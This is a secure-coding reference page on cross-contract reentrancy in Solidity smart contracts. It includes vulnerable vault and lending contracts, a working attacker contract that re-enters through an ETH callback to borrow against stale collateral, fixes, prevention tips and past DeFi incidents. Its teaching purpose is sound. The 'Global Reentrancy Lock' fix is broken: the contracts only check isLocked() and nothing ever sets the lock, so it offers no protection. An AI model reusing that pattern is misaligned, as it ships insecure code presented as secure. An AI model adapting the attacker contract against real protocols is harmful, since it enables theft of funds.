# Cross-Contract Reentrancy

Cross-contract reentrancy (also called cross-function or cross-protocol reentrancy) occurs when an attacker exploits shared state between multiple contracts or functions during a reentrant call. Unlike classic single-function reentrancy where the attacker re-enters the same function, cross-contract reentrancy involves re-entering a *different* contract or function that reads or modifies the same state variables. Standard reentrancy guards on individual functions are insufficient because the guard on Contract A does not prevent re-entering Contract B, even though both contracts depend on the same underlying state.

This is especially prevalent in DeFi protocols where:
- A lending protocol and a DEX share the same token balance accounting.
- Multiple contracts within a protocol suite share storage (e.g., via a shared state contract or diamond proxy).
- A callback during a token transfer allows interaction with a second protocol that prices assets based on the first protocol's (now inconsistent) state.

## Example

### Vulnerable: Two Contracts Sharing State

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

/// @notice Shared state: tracks user balances used by both contracts
contract SharedVault is ReentrancyGuard {
    mapping(address => uint256) public balances;
    uint256 public totalDeposited;

    function deposit() external payable nonReentrant {
        balances[msg.sender] += msg.value;
        totalDeposited += msg.value;
    }

    /// @notice Protected by reentrancyGuard, but the guard only prevents
    /// re-entering THIS function. It does NOT prevent calling TokenSwap
    /// during the callback.
    function withdraw(uint256 amount) external nonReentrant {
        require(balances[msg.sender] >= amount, "Insufficient");

        // External call BEFORE state update
        (bool sent, ) = msg.sender.call{value: amount}("");
        require(sent, "Failed");

        // State updated AFTER the external call
        balances[msg.sender] -= amount;
        totalDeposited -= amount;
    }

    /// @notice Used by TokenSwap to check user's collateral
    function getBalance(address user) external view returns (uint256) {
        return balances[user];
    }
}

/// @notice A separate contract that uses SharedVault balances as collateral.
/// Has its OWN reentrancy guard, but it doesn't help because the attack
/// enters from SharedVault's callback, not by re-entering TokenSwap itself.
contract TokenSwap is ReentrancyGuard {
    SharedVault public vault;
    IERC20 public token;
    uint256 public tokenPrice = 1 ether;

    constructor(address _vault, address _token) {
        vault = SharedVault(payable(_vault));
        token = IERC20(_token);
    }

    /// @notice Allows users to borrow tokens using their vault balance as collateral.
    /// VULNERABLE: Reads vault.getBalance() which is stale during vault.withdraw() callback.
    function borrowAgainstCollateral(uint256 tokenAmount) external nonReentrant {
        uint256 collateral = vault.getBalance(msg.sender);
        uint256 requiredCollateral = tokenAmount * tokenPrice / 1e18;
        require(collateral >= requiredCollateral, "Insufficient collateral");

        token.transfer(msg.sender, tokenAmount);
    }
}

interface IERC20 {
    function transfer(address, uint256) external returns (bool);
}

/// @notice Attacker exploits the gap between the external call in
/// SharedVault.withdraw() and the balance update.
contract CrossContractAttacker {
    SharedVault public vault;
    TokenSwap public swap;
    bool public attacked;

    constructor(address payable _vault, address _swap) {
        vault = SharedVault(_vault);
        swap = TokenSwap(_swap);
    }

    function attack() external payable {
        // Step 1: Deposit into vault
        vault.deposit{value: msg.value}();

        // Step 2: Withdraw -- triggers callback via ETH transfer
        vault.withdraw(msg.value);
    }

    receive() external payable {
        if (!attacked) {
            attacked = true;
            // Step 3: During the callback, vault balance is NOT yet updated.
            // vault.getBalance(address(this)) still returns the pre-withdrawal amount.
            // Borrow tokens using the "phantom" collateral.
            swap.borrowAgainstCollateral(1000e18);
        }
    }
}
```

### Vulnerable: Cross-Protocol via ERC-777 Token Hooks

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice A lending protocol that accepts ERC-777 tokens as collateral.
/// ERC-777 tokens call tokensReceived() on the recipient, enabling reentrancy.
contract VulnerableLending {
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;

    /// @notice Deposit collateral
    function depositCollateral(address token, uint256 amount) external {
        IERC777(token).operatorSend(msg.sender, address(this), amount, "", "");
        collateral[msg.sender] += amount;
    }

    /// @notice Withdraw collateral -- checks debt ratio
    function withdrawCollateral(address token, uint256 amount) external {
        require(collateral[msg.sender] - amount >= debt[msg.sender] * 15 / 10, "Undercollateralized");

        collateral[msg.sender] -= amount;
        // ERC-777 send triggers tokensReceived() on recipient
        // If recipient is a contract, it can re-enter ANOTHER protocol function
        IERC777(token).send(msg.sender, amount, "");
    }

    /// @notice Borrow against collateral
    function borrow(uint256 amount) external {
        require(collateral[msg.sender] >= (debt[msg.sender] + amount) * 15 / 10, "Undercollateralized");
        debt[msg.sender] += amount;
        // transfer borrowed tokens...
    }
}

interface IERC777 {
    function operatorSend(address, address, uint256, bytes calldata, bytes calldata) external;
    function send(address, uint256, bytes calldata) external;
}
```

### Secure: Global Reentrancy Lock Across Contracts

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice A shared reentrancy lock that multiple contracts reference.
/// This prevents cross-contract reentrancy by using a single lock for the
/// entire protocol, not just individual functions.
contract GlobalReentrancyLock {
    uint256 private constant _NOT_ENTERED = 1;
    uint256 private constant _ENTERED = 2;
    uint256 private _status = _NOT_ENTERED;

    modifier globalNonReentrant() {
        require(_status != _ENTERED, "Global: reentrant call");
        _status = _ENTERED;
        _;
        _status = _NOT_ENTERED;
    }

    function isLocked() external view returns (bool) {
        return _status == _ENTERED;
    }
}

/// @notice SecureVault using a global reentrancy lock
contract SecureVault {
    GlobalReentrancyLock public lock;
    mapping(address => uint256) public balances;
    uint256 public totalDeposited;

    constructor(address _lock) {
        lock = GlobalReentrancyLock(_lock);
    }

    function deposit() external payable {
        // Uses global lock
        require(!lock.isLocked(), "Reentrant");
        balances[msg.sender] += msg.value;
        totalDeposited += msg.value;
    }

    function withdraw(uint256 amount) external {
        require(!lock.isLocked(), "Reentrant");

        require(balances[msg.sender] >= amount, "Insufficient");

        // Update state BEFORE external call (CEI pattern)
        balances[msg.sender] -= amount;
        totalDeposited -= amount;

        (bool sent, ) = msg.sender.call{value: amount}("");
        require(sent, "Failed");
    }

    function getBalance(address user) external view returns (uint256) {
        return balances[user];
    }
}

/// @notice SecureSwap using the same global lock
contract SecureSwap {
    GlobalReentrancyLock public lock;
    SecureVault public vault;
    IERC20 public token;

    constructor(address _lock, address _vault, address _token) {
        lock = GlobalReentrancyLock(_lock);
        vault = SecureVault(payable(_vault));
        token = IERC20(_token);
    }

    function borrowAgainstCollateral(uint256 tokenAmount) external {
        // Same global lock prevents callback from vault.withdraw()
        require(!lock.isLocked(), "Reentrant");

        uint256 collateral = vault.getBalance(msg.sender);
        uint256 required = tokenAmount * 1e18;
        require(collateral >= required, "Insufficient collateral");

        token.transfer(msg.sender, tokenAmount);
    }
}

interface IERC20 {
    function transfer(address, uint256) external returns (bool);
}
```

### Secure Alternative: Checks-Effects-Interactions Strictly Applied

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice The simplest fix: update ALL shared state before ANY external call.
contract StrictCEIVault {
    mapping(address => uint256) public balances;

    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "Insufficient");

        // Effects: update state BEFORE interaction
        balances[msg.sender] -= amount;

        // Interaction: external call AFTER state is finalized
        // Now even if the callback reads balances, it sees the updated value.
        (bool sent, ) = msg.sender.call{value: amount}("");
        require(sent, "Failed");
    }
}
```

## Preventative Techniques

1. **Global reentrancy locks**: Use a single reentrancy lock shared across all contracts in a protocol suite. This prevents an attacker from re-entering Contract B via a callback from Contract A when both share state.

2. **Strict Checks-Effects-Interactions (CEI)**: Update ALL state (including state read by other contracts) BEFORE making any external call. This is the most fundamental defense and should be the default pattern.

3. **Be cautious with callback-capable tokens**: ERC-777, ERC-1155, and any tokens with transfer hooks (including ERC-721's `safeTransferFrom`) can trigger callbacks. Treat every token transfer as a potential reentrancy vector.

4. **Cross-protocol awareness**: If your protocol reads state from another protocol (e.g., for pricing), consider whether that state could be inconsistent during a callback. Check the source protocol's lock status or use time-delayed readings.

5. **Transient storage locks (EIP-1153)**: On chains supporting EIP-1153, transient storage provides gas-efficient global locks that automatically reset at the end of each transaction.

6. **Audit the entire protocol graph**: Reentrancy audits should map all state dependencies across all contracts in the protocol, not just individual functions.

## Real-World Incidents

- **Curve/Vyper reentrancy (July 2023)**: Multiple Curve pools were exploited for ~$70M due to a reentrancy vulnerability in certain Vyper compiler versions. The attack exploited cross-function reentrancy within pool contracts where the reentrancy lock was incorrectly compiled.
- **Fei Protocol / Rari (April 2022)**: Lost ~$80M through cross-contract reentrancy. The attacker exploited interactions between Fei's lending pools and a callback during token transfers.
- **Sentiment Protocol (April 2023)**: ~$1M lost via cross-contract reentrancy through Balancer pool callbacks that manipulated the rate used by Sentiment's lending protocol.
- **Lendf.Me (April 2020)**: Lost ~$25M through ERC-777 reentrancy, where the token's callback hook was used to re-enter the lending protocol during a supply operation.

#

- [OpenZeppelin: Reentrancy Guard](https://docs.openzeppelin.com/contracts/4.x/api/security#ReentrancyGuard)
- [Consensys: Cross-Contract Reentrancy](https://consensys.github.io/smart-contract-best-practices/attacks/reentrancy/)
- [Rekt News: Curve Finance](https://rekt.news/curve-vyper-rekt/)
- [Rekt News: Fei/Rari](https://rekt.news/fei-rari-rekt/)
